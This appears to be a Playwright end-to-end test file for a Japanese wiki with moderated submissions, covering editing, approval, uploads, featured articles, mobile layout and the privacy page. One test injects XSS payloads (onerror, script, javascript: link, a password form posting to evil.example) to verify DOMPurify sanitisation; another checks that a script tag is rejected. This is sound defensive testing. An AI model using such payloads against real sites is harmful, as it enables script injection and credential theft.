    await page.screenshot({ path: `${SHOTS}/05-edit-preview.png`, fullPage: true });

    await page.getByRole('tab', { name: '編集' }).click();
    await expect(page.locator('#edit-pane')).toBeVisible();
    expect(errors).toEqual([]);
  });

  test('プレビューは DOMPurify で無害化される（見出し 2 つなら目次なし）', async ({ page, context }) => {
    const { errors } = await setup(page, context);
    await page.goto('/edit.html');
    await expect(page.locator('#firstHeading')).toHaveText('新しいページを作成');
    await page.locator('#wpTitle').fill('テスト');
    await page.locator('#wpTextbox1').fill([
      '## 一つ目',
      '<img src="x" onerror="window.__xss=1">',
      '<script>window.__xss=2<\/script>',
      '[危ないリンク](javascript:window.__xss=3)',
      '<a href="https://example.com/">外部</a>',
      '<div style="position:fixed;inset:0">上に被せる</div>',
      '<form action="https://evil.example"><input type="password" name="pw"><button>送信</button></form>',
      '<iframe src="https://example.com"></iframe>',
      '<div id="content">偽物</div>',
      '## 二つ目',
      '- [x] タスク',
    ].join('\n\n'));
    await page.getByRole('tab', { name: 'プレビュー' }).click();
    const preview = page.locator('#wikiPreview');
    await expect(preview.locator('h2')).toHaveCount(2);
    await expect(preview.locator('#toc')).toHaveCount(0);
    await expect(preview.locator('script, iframe, form, button, [onerror], [style], input[type="password"]')).toHaveCount(0);
    await expect(preview.locator('[id="content"]')).toHaveCount(0);
    await expect(preview.locator('a', { hasText: '危ないリンク' })).not.toHaveAttribute('href', /javascript/i);
    await expect(preview.locator('a', { hasText: '外部' })).toHaveAttribute('rel', 'noopener noreferrer nofollow');
    await expect(preview.locator('input[type="checkbox"]')).toBeDisabled();
    await page.waitForTimeout(200);
    expect(await page.evaluate(() => window.__xss)).toBeUndefined();
    // 残ってよいのは、<img src="x"> の 404 と、DOMPurify が実行されない DOMParser で読むときの CSP 報告（onerror・style）だけ
    const unexpected = errors.filter((e) => !/Failed to load resource/.test(e) &&
      !/(Executing inline event handler|Applying inline style) violates the following Content Security Policy/.test(e));
    expect(unexpected).toEqual([]);
  });

  test('ログインしていないと「Discord でログインして投稿する」。押すと下書きを残してログインへ行き、戻ると下書きが戻る', async ({ page, context }) => {
    const { errors } = await setup(page, context);
    await page.goto(`/edit.html?p=${enc('はじめかた')}`);
    const button = page.locator('#submit-button');
    await expect(button).toHaveText('Discord でログインして投稿する');
    await page.locator('#wpTextbox1').fill('ログインの前に書いた本文\n');
    // 本物の Discord へは行かせず、ログインの入口に来たことだけ確かめて、手元のログインで戻る
    await page.route('**/auth/login?**', (route) => {
      const back = new URL(route.request().url()).searchParams.get('return');
      route.fulfill({ status: 302, headers: { Location: `/auth/dev-login?id=${uniq('u')}&name=${enc('もどる人')}&return=${enc(back)}` } });
    });
    await button.click();
    await expect(page).toHaveURL(new RegExp(`/edit(\\.html)?\\?p=${enc('はじめかた')}$`));
    await expect(page.locator('.login-as')).toContainText('もどる人');
    await expect(page.locator('#wpTextbox1')).toHaveValue('ログインの前に書いた本文\n');
    await expect(page.locator('#draft-status')).toContainText('下書きを戻しました');
    await expect(button).toHaveText('投稿する');
    expect(errors).toEqual([]);
  });

  test('投稿 → 承認待ちに出る → 運営が差分を見て承認 → 記事に出る・履歴に残る', async ({ page, context, browser }) => {
    const { errors } = await setup(page, context);
    const title = uniq('テスト記事');
    const uid = await login(page, { name: 'かくひと', verified: true }, `/edit.html?p=${enc(title)}`);
    await expect(page.locator('.login-as')).toContainText('かくひと');
    await expect(page.locator('.login-as .user-badge.verified')).toHaveText('✔ 認証済み');
    await page.locator('#wpTextbox1').fill('はじめての本文。[[はじめかた]]\n');
    await page.locator('#wpSummary').fill('新しく作った');
    await page.locator('#submit-button').click();
    await expect(page.locator('#submit-result')).toContainText('チェックを入れてください');
    await page.locator('#wpAgree').check();
    await page.locator('#submit-button').click();
    await expect(page.locator('#submit-result .mw-message-box-success')).toContainText('投稿しました');
    await page.screenshot({ path: `${SHOTS}/06-submitted.png`, fullPage: true });

    // 承認されるまでは、ほかの人には見えない
    await page.goto(`/?p=${enc(title)}`);
    await expect(page.locator('.noarticletext')).toBeVisible();
    await page.goto('/?special=pending');
    await expect(page.locator('.pending-list li', { hasText: title })).toContainText('かくひと');

    // 運営
    const adminContext = await browser.newContext();
    const admin = await adminContext.newPage();
    await login(admin, { admin: true, name: '運営さん' }, '/?special=pending');
    await expect(admin.locator('#pt-review')).toContainText('承認待ち');
    await admin.locator('.pending-list li', { hasText: title }).locator('a', { hasText: '中身を見る' }).click();
    await expect(admin.locator('.wiki-diff tr.diff-add')).toContainText('はじめての本文。');
    await expect(admin.locator('.rev-preview a.wikilink', { hasText: 'はじめかた' })).toBeVisible();
    await admin.screenshot({ path: `${SHOTS}/07-review.png`, fullPage: true });
    await admin.locator('#review-approve').click();
    await expect(admin.locator('.review-result')).toContainText('承認して公開しました');
    await adminContext.close();

    await page.goto(`/?p=${enc(title)}`);
    await expect(page.locator('#mw-content-text')).toContainText('はじめての本文。');
    await expect(page.locator('#footer-info-lastmod')).toContainText('かくひと ✔');
    await page.locator('#ca-history a').click();
    await expect(page.locator('#firstHeading')).toHaveText(`「${title}」の変更履歴`);
    await expect(page.locator('.history-list li').first()).toContainText('新しく作った');
    await expect(page.locator('.history-list li').first()).toContainText('いまの版');

    // 自分の投稿：公開になっている
    await page.goto(`/?special=contributions&user=${enc(uid)}`);
    await expect(page.locator('#firstHeading')).toHaveText('自分の投稿');
    await expect(page.locator('.history-list li', { hasText: title }).locator('.rev-status')).toHaveText('公開');
    expect(errors).toEqual([]);
  });

  test('運営が差し戻すと、理由が投稿した人に見える。運営の投稿はすぐ公開', async ({ page, context, browser }) => {
    await setup(page, context);
    const title = uniq('差し戻し');
    const uid = await login(page, { name: 'ためすひと' }, `/edit.html?p=${enc(title)}`);
    await page.locator('#wpTextbox1').fill('だめな本文\n');
    await page.locator('#wpAgree').check();
    await page.locator('#submit-button').click();
    await expect(page.locator('#submit-result .mw-message-box-success')).toBeVisible();
    const revLink = await page.locator('#submit-result a', { hasText: '投稿した内容を見る' }).getAttribute('href');

    const adminContext = await browser.newContext();
    const admin = await adminContext.newPage();
    await login(admin, { admin: true }, revLink.replace(/^\./, ''));
    await admin.locator('#review-note').fill('出典を書いてください');
    await admin.locator('#review-reject').click();
    await expect(admin.locator('.review-result')).toContainText('差し戻しました');

    // 運営が直接書くと、承認なしで公開される
    const own = uniq('運営の記事');
    await admin.goto(`/edit.html?p=${enc(own)}`);
    await expect(admin.locator('#submit-button')).toHaveText('保存する（すぐ公開）');
    await admin.locator('#wpTextbox1').fill('運営が書いた本文\n');
    await admin.locator('#wpAgree').check();
    await admin.locator('#submit-button').click();
    await expect(admin).toHaveURL(new RegExp(`\\?p=${enc(own)}$`));
    await expect(admin.locator('#mw-content-text')).toContainText('運営が書いた本文');
    await adminContext.close();

    await page.goto(`/?special=contributions&user=${enc(uid)}`);
    await expect(page.locator('.history-list li', { hasText: title }).locator('.rev-status')).toContainText('差し戻し：出典を書いてください');
  });

  test('投稿の前に確認する（不正な名前・既存の名前・禁止記述・未変更）', async ({ page, context }) => {
    await setup(page, context);
    await login(page, {}, '/edit.html');
    const result = page.locator('#submit-result');
    await page.locator('#wpAgree').check();

    await page.locator('#wpTitle').fill('a/b');
    await expect(page.locator('#title-hint')).toHaveClass(/error/);
    await page.locator('#wpTextbox1').fill('本文');
    await page.locator('#submit-button').click();
    await expect(result).toContainText('使えない文字');

    await page.locator('#wpTitle').fill('はじめかた');
    await expect(page.locator('#title-hint')).toContainText('既にあります');
    await page.locator('#submit-button').click();
    await expect(result).toContainText('既にあります');

    await page.locator('#wpTitle').fill('安全なページ');
    await page.locator('#wpTextbox1').fill('こんにちは\n<script>alert(1)</script>');
    await page.locator('#submit-button').click();
    await expect(result).toContainText('<script（2行目）');

    await page.locator('#wpTextbox1').fill('');
    await page.locator('#submit-button').click();
    await expect(result).toContainText('本文が空です');

    page.on('dialog', (d) => d.accept());
    await page.goto(`/edit.html?p=${enc('はじめかた')}`);
    await page.locator('#wpAgree').check();
    await page.locator('#submit-button').click();
    await expect(page.locator('#submit-result')).toContainText('内容が変更されていません');
  });

  test('画像ボタンでアップロードすると本文に貼られ、承認までは本人にだけ見える', async ({ page, context, browser }) => {
    const { errors } = await setup(page, context);
    await login(page, {}, `/edit.html?p=${enc(uniq('画像'))}`);
    // 1×1 の PNG（毎回ちがう画像にするため、最後に色を変えた 1 バイトを足す）
    const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
    await page.locator('#image-file').setInputFiles({ name: 'スクショ.png', mimeType: 'image/png', buffer: Buffer.concat([png, Buffer.from(uniq('x'))]) });
    await expect(page.locator('#upload-status')).toContainText('画像を貼りました');
    const md = await page.locator('#wpTextbox1').inputValue();
    const src = /!\[スクショ\]\((\/files\/[0-9a-f]{32}\.(?:avif|webp|png|jpg))\)/.exec(md)?.[1];
    expect(src, md).toBeTruthy();
    expect((await page.request.get(src)).status()).toBe(200);
    const other = await browser.newContext();
    expect((await other.request.get(`http://localhost:8787${src}`)).status()).toBe(404);
    await other.close();
    expect(errors).toEqual([]);
  });

  test('画像付きの詳しい手順が編集画面に出て、閉じた状態を覚える', async ({ page, context }) => {
    const { errors } = await setup(page, context);
    await page.goto(`/edit.html?p=${enc('はじめかた')}`);
    const howto = page.locator('#howto');
    await expect(howto).toHaveAttribute('open', '');
    await expect(howto.locator('h2', { hasText: '投稿する' })).toBeVisible();
    await expect(howto.locator('#toc')).toHaveCount(0);
    const imgs = howto.locator('img');
    await expect(imgs).toHaveCount(2);
    for (const img of await imgs.all()) {
      await img.scrollIntoViewIfNeeded();
      await expect.poll(() => img.evaluate((i) => i.complete && i.naturalWidth)).toBeGreaterThan(0);
    }
    await page.locator('#submit-steps').scrollIntoViewIfNeeded();
    await page.screenshot({ path: `${SHOTS}/08-edit-with-guide.png`, fullPage: true });

    await howto.locator('summary').click();
    await expect(howto).not.toHaveAttribute('open', '');
    await page.reload();
    await expect(page.locator('#howto')).not.toHaveAttribute('open', '');
    expect(errors).toEqual([]);
  });

  test('未保存の変更があるとページを離れるときに確認が出る', async ({ page, context }) => {
    await setup(page, context);
    await page.goto(`/edit.html?p=${enc('はじめかた')}`);
    await page.locator('#wpTextbox1').click();
    await page.keyboard.type('変更');
    const dialogPromise = page.waitForEvent('dialog');
    await page.close({ runBeforeUnload: true });
    const dialog = await dialogPromise;
    expect(dialog.type()).toBe('beforeunload');
    await dialog.accept();
  });
});

test.describe('おすすめ記事', () => {
  /** サーバーに直接頼む（そのページのログインのクッキーで。断られてもブラウザーのエラーには出ない） */
  const setFeatured = (page, title, featured) => page.request.post('/api/feature', {
    headers: { Origin: 'http://localhost:8787' }, data: { title, featured },
  }).then((r) => r.status());

  test('運営が選ぶと、記事に星・メインページに「今日のおすすめ記事」・一覧に出る。外すと消える。ほかの人は選べない', async ({ page, browser }) => {
    const { errors } = await setup(page);
    const title = '投稿のしかた';

    // ふつうの人：ボタンは出ず、サーバーにも断られる
    await login(page, { name: 'みるひと' }, `/?p=${enc(title)}`);
    await expect(page.locator('#mw-content-text h2').first()).toBeVisible();
    await expect(page.locator('#pt-user')).toBeVisible();
    await expect(page.locator('#t-feature')).toHaveCount(0);
    expect(await setFeatured(page, title, true)).toBe(403);

    const adminContext = await browser.newContext();
    const admin = await adminContext.newPage();
    await login(admin, { admin: true }, '/');
    // 前のテストの残りがあれば外して、おすすめを 0 本にしてから始める
    const left = await admin.evaluate(() => fetch('/pages/index.json', { cache: 'no-store' }).then((r) => r.json()).then((l) => l.filter((p) => p.featured).map((p) => p.title)));
    for (const t of left) expect(await setFeatured(admin, t, false)).toBe(200);
    expect(await setFeatured(admin, 'メインページ', true)).toBe(400);
    await admin.reload();
    await expect(admin.locator('.featured-empty')).toContainText('おすすめ記事がまだありません');

    // 記事のツールから選ぶ
    await admin.goto(`/?p=${enc(title)}`);
    await expect(admin.locator('.featured-star')).toHaveCount(0);
    await admin.locator('#t-feature-button', { hasText: 'おすすめ記事にする' }).click();
    await expect(admin.locator('.featured-star')).toBeVisible();
    await expect(admin.locator('#t-feature-button')).toHaveText('おすすめ記事から外す');

    // メインページ（だれが見ても同じ）：導入文のあと・目次の前に、絵・題名・要約・続きを読む
    await page.goto('/');
    const box = page.locator('.featured-box');
    await expect(box.locator('.featured-heading')).toHaveText('今日のおすすめ記事');
    await expect(box.locator('.featured-title')).toHaveText(title);
    await expect(box.locator('.featured-title')).toHaveAttribute('href', `./?p=${enc(title)}`);
    await expect(box.locator('.featured-thumb img')).toHaveAttribute('src', /^img\/guide\/.+\.avif$/);
    await expect.poll(() => box.locator('.featured-thumb img').evaluate((i) => i.complete && i.naturalWidth)).toBeGreaterThan(0);
    await expect(box.locator('.featured-more')).toContainText('おすすめ記事の一覧（1）');
    expect(await box.evaluate((b) => b.parentElement.id)).toBe('mw-content-text');
    expect(await box.evaluate((b) => b.nextElementSibling && b.nextElementSibling.id)).toBe('toc');
    await expect(box).not.toHaveCSS('text-align', 'center');
    await page.screenshot({ path: `${SHOTS}/featured-main.png` });

    // 一覧・メニュー・運営の記録
    await page.locator('#n-featured a').click();
    await expect(page.locator('#firstHeading')).toHaveText('おすすめ記事');
    await expect(page.locator('.featured-list li')).toHaveCount(1);
    await expect(page.locator('.featured-list li').first()).toContainText(title);
    await expect(page.locator('.featured-today')).toHaveText('今日のおすすめ');
    await admin.goto('/?special=log');
    await expect(admin.locator('.history-list li').first()).toContainText(`おすすめ記事にする ${title}`);

    // 外す
    await admin.goto(`/?p=${enc(title)}`);
    await admin.locator('#t-feature-button', { hasText: 'おすすめ記事から外す' }).click();
    await expect(admin.locator('#t-feature-button')).toHaveText('おすすめ記事にする');
    await expect(admin.locator('.featured-star')).toHaveCount(0);
    await adminContext.close();
    await page.goto('/');
    await expect(page.locator('#mw-content-text h2').first()).toBeVisible();
    await expect(page.locator('.featured-box')).toHaveCount(0);
    expect(errors).toEqual([]);
  });
});

test.describe('スマホ', () => {
  test.use({ viewport: { width: 390, height: 844 }, hasTouch: true });

  test('メニューが開閉でき、横にはみ出さない', async ({ page, context }) => {
    const { errors } = await setup(page, context);
    await page.goto('/');
    await expect(page.locator('#firstHeading')).toHaveText('メインページ');
    await expect(page.locator('#mw-mobile-header')).toBeVisible();
    await expect(page.locator('#mw-panel')).toBeHidden();
    expect(await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth)).toBeLessThanOrEqual(0);
    await page.screenshot({ path: `${SHOTS}/09-mobile-main.png`, fullPage: true });

    await page.locator('#mw-menu-toggle').click();
    await expect(page.locator('#mw-panel')).toBeVisible();
    await expect(page.locator('#n-howto a')).toBeVisible();
    await page.waitForTimeout(300);
    await page.screenshot({ path: `${SHOTS}/10-mobile-menu.png` });
    await page.locator('#mw-panel-overlay').click({ position: { x: 370, y: 400 } });
    await expect(page.locator('#mw-panel')).toBeHidden();

    await page.goto(`/edit.html?p=${enc('はじめかた')}`);
    await expect(page.locator('#wpTextbox1')).toBeVisible();
    await expect(page.locator('#howto img').first()).toBeVisible();
    expect(await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth)).toBeLessThanOrEqual(0);
    await page.screenshot({ path: `${SHOTS}/11-mobile-edit.png`, fullPage: true });
    expect(errors).toEqual([]);
  });
});

test.describe('プライバシーポリシー', () => {
  test('URL で開けて、JavaScript なしでも読め、一覧・検索・検索エンジンには出ない', async ({ page, browser }) => {
    const { errors } = await setup(page);
    await page.goto('/privacy-policy.html');
    await expect(page.locator('h1')).toHaveText('プライバシーポリシー');
    await expect(page.locator('h2')).toHaveCount(11);
    await expect(page.locator('meta[name="robots"]')).toHaveAttribute('content', 'noindex');
    expect(await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth)).toBeLessThanOrEqual(0);
    await page.screenshot({ path: `${SHOTS}/12-privacy-policy.png`, fullPage: true });

    // 一覧と全文検索のデータに入っていない
    const index = await (await page.request.get('/pages/index.json')).text();
    const search = await (await page.request.get('/pages/search.json')).text();
    expect(index).not.toContain('プライバシーポリシー');
    expect(search).not.toContain('プライバシーポリシー');

    // JavaScript を切っても本文が読める（審査で機械的に読まれるとき用）
    const noJs = await browser.newContext({ javaScriptEnabled: false });
    const plain = await noJs.newPage();
    await plain.goto('/privacy-policy.html');
    await expect(plain.locator('h1')).toHaveText('プライバシーポリシー');
    await expect(plain.getByText('取得する情報')).toBeVisible();
    await noJs.close();
    expect(errors).toEqual([]);
  });
});
